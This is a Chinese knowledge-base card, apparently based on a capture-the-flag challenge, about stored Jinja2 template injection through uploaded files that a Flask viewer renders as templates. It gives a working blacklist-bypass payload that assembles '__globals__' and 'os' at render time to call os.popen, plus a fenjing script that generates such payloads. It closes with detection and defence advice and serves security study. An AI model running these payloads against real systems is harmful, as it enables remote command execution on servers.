---
id: web-python-ssti-upload-file-content-render-template-blacklist
title: 上传文件内容被查看接口当 Jinja2 模板渲染：文件内容黑名单（含下划线）下的字符串合成绕过
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-stored-ssti-uploaded-file-content-blacklist
tags:
- python
- flask
- jinja2
- ssti
- file-upload
- waf-bypass
- stored
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1059
  verified_at: '2026-12-11T02:51:46+08:00'
  notes: 已对照原文与13张图核对：上传1.text内容{{8*8}}查看页回显64，/file/1.text将文件内容经format嵌入后render_template_string；黑名单['_','os','subclasses','__builtins__','__globals__','flag']、'so'[::-1]、lipsum取_、g.pop链payload与原文一致；存储型SSTI入口与既有长度分流/字符黑名单卡不同链；CTF题无版本信息
url: /docs/web/python/ssti/web-python-ssti-upload-file-content-render-template-blacklist/
draft: false
kb_aliases:
- 上传文件 SSTI
- 文件内容当模板
- 查看文件 render_template_string
- 下划线黑名单绕过
- lipsum batch 取字符
- 字符串反序得到 os
- g.pop __globals__ 链
---

## 一句话结论

当应用允许上传 txt/md 等文本文件，并在“查看文件”接口把文件内容通过 `str.format` 拼进 HTML 字符串后调用 `render_template_string` 渲染时，上传的文件内容就是模板源码，形成存储型 Jinja2 SSTI；若查看前对文件内容做子串黑名单（本例含 `_`、`os`、`subclasses`、`__builtins__`、`__globals__`、`flag`），可在模板渲染期合成被禁字符串——`'so'[::-1]` 得到 `os`、用过滤器输出按索引取出 `_` 再 `*2` 拼出 `__globals__` 等、经 `g.pop['__globals__']['__builtins__']['__import__']` 调用 `os.popen`——从而绕过过滤执行命令。

## 原理

- **注入点是模板源码而不是模板变量**：查看接口读取文件内容 `file_data` 后，用 `"<html>...<pre>{data}</pre>...</html>".format(name=..., data=file_data)` 拼成 `tmp_str`，再 `render_template_string(tmp_str)`。文件内容因此进入 Jinja2 解析器；上传即注入，访问查看页时触发（存储型）。
- **为什么先传后看也能利用**：`render_template_string` 把整段字符串当模板源码解析，`{{ }}`/`{% %}` 都会在渲染时求值；文件只是载荷容器，上传接口本身不需要任何模板能力。
- **WAF 是查看时的子串扫描**：`contains_dangerous_keywords` 读取文件内容并检查 `['_', 'os', 'subclasses', '__builtins__', '__globals__', 'flag']`，命中则删除文件并返回 WAF 错误。它检查的是文件原文，而 Jinja2 的表达式在渲染期才拼接字符串，源码中可以完全不出现被禁子串。
- **下划线合成**：黑名单连单个 `_` 都拦。`lipsum|escape|batch(22)|first|last` 会从过滤器输出字符串中按固定位置取出一个字符（本例为 `_`），把该字符赋给变量 `ts` 后，`ts*2+'globals'+ts*2` 即渲染期的 `__globals__`；同理拼出 `__builtins__`、`__import__`。
- **关键字合成**：`'so'[::-1]` 在运行期反转得到 `os`，请求与文件中不含连续 `os` 子串。
- **调用链**：`g` 是 Flask 模板全局；`g.pop` 是绑定方法对象，Jinja2 的 `foo[key]` 在下标失败后会回退 `getattr`，因此 `g.pop[gl]` 等价于取该方法的 `__globals__` 字典，再依次 `['__builtins__']`、`['__import__']` 得到 import 函数并导入 `os`，`.popen('ls').read()` 回显命令输出。
- **绕过成立的前提**：黑名单只做原文子串匹配、模板未启用沙箱、`lipsum`/`g` 等全局可用；工具 fenjing 可按同样的 `waf(s)` 约束自动搜索这类等价表达式。

## 触发条件

- 应用提供文件上传（本例允许 `txt/log/text/md/jpg/png/gif`）与文件查看接口，查看时把文件内容当模板源码渲染（`render_template_string`、`Template(...).render` 等），而不是作为模板变量传入。
- 查看接口对文件内容有关键字黑名单，但只做子串匹配，且允许 `{% %}`、过滤器、字符串运算等语法通过。
- 模板运行在非沙箱环境，`lipsum`/`g` 等全局可用，`os` 可达。
- 上传文件的扩展名通过白名单；查看接口能按文件名读取到上传内容。

## 利用步骤

1. 上传内容为 `{{8*8}}` 的 `1.text`，访问查看页 `/file/1.text`，页面显示 `64`，确认文件内容被当模板求值。
2. 记下文件内容黑名单（本例为 `_`、`os`、`subclasses`、`__builtins__`、`__globals__`、`flag`），构造不出现这些子串的表达式。
3. 用 `'so'[::-1]` 得到 `os`；用 `lipsum|escape|batch(22)|first|last` 取 `_`，`ts*2+'globals'+ts*2` 拼 `__globals__`，同法拼 `__builtins__`、`__import__`。
4. 组装 `{{g.pop[gl][bu][im](pi).popen('ls').read()}}`，上传后访问查看页，命令输出随页面回显。
5. 也可把黑名单写成 `waf(s)` 函数交给 fenjing：`exec_cmd_payload(waf, "ls")` 自动生成满足约束的 payload，再按目标版本微调过滤器与索引。

## PoC

探测：

```text
1.text 内容：{{8*8}}
访问 /file/1.text 回显：文件内容：1.text  64
```

绕过黑名单的 payload（上传为任意 .text/.md 文件后访问查看页）：

```jinja2
{%set pi='so'[::-1]%}{%set ts=lipsum|escape|batch(22)|first|last%}{%set gl=ts*2+'globals'+ts*2%}{%set bu=ts*2+'builtins'+ts*2%}{%set im=ts*2+'import'+ts*2%}{{g.pop[gl][bu][im](pi).popen('ls').read()}}
```

fenjing 自动生成（黑名单与查看接口一致）：

```python
from fenjing import exec_cmd_payload

def waf(s: str):
    for pattern in ['_', 'os', 'subclasses', '__builtins__', '__globals__', 'flag']:
        if pattern in s:
            return False
    return True

print(exec_cmd_payload(waf, "ls")[0])
```

## 变体与关联

- 变体：若无下划线黑名单，可直接 `{{g.pop.__globals__.__builtins__.__import__('os').popen('ls').read()}}`；`g`/`cycler`/`lipsum`/`request` 等全局均可作为 `__globals__` 入口。
- 变体：黑名单若拦 `{{`，可改用 `{%print ...%}` 语句块；若拦点号/中括号，可用 `|attr(...)` 与 `__getitem__` 等价写法。
- 关联：Jinja2 黑名单下用过滤器字符串作字符集、`dict|join` 拼关键字、fenjing 自动搜索的既有手法；留言板等存储型 SSTI 卡（注入源不同、最终 sink 相同）。
- 边界：模板启用 `SandboxedEnvironment`、黑名单改为 AST/语义检测、或查看接口把内容作为变量传入时，本链不成立。

## 检测与防御

- 检测：上传目录中出现含 `{{`、`{%`、`?new`、`popen`、`__globals__` 的文本文件；查看接口的响应出现算术结果/命令输出；同一文件上传后立即被访问。
- 防御：不要渲染用户上传的内容；查看文件时用转义后的纯文本展示（`{{ data }}` 变量）或直接 `send_file`，禁止 `render_template_string` 处理文件内容。
- 加固：模板引擎使用沙箱与固定模板；若必须做内容模板化，采用白名单语法或独立的安全模板语言；对上传内容做语法级检测（AST）而非子串黑名单。
- 响应：发现可疑上传时隔离文件、排查进程创建与命令执行日志，检查同目录其他被渲染文件。
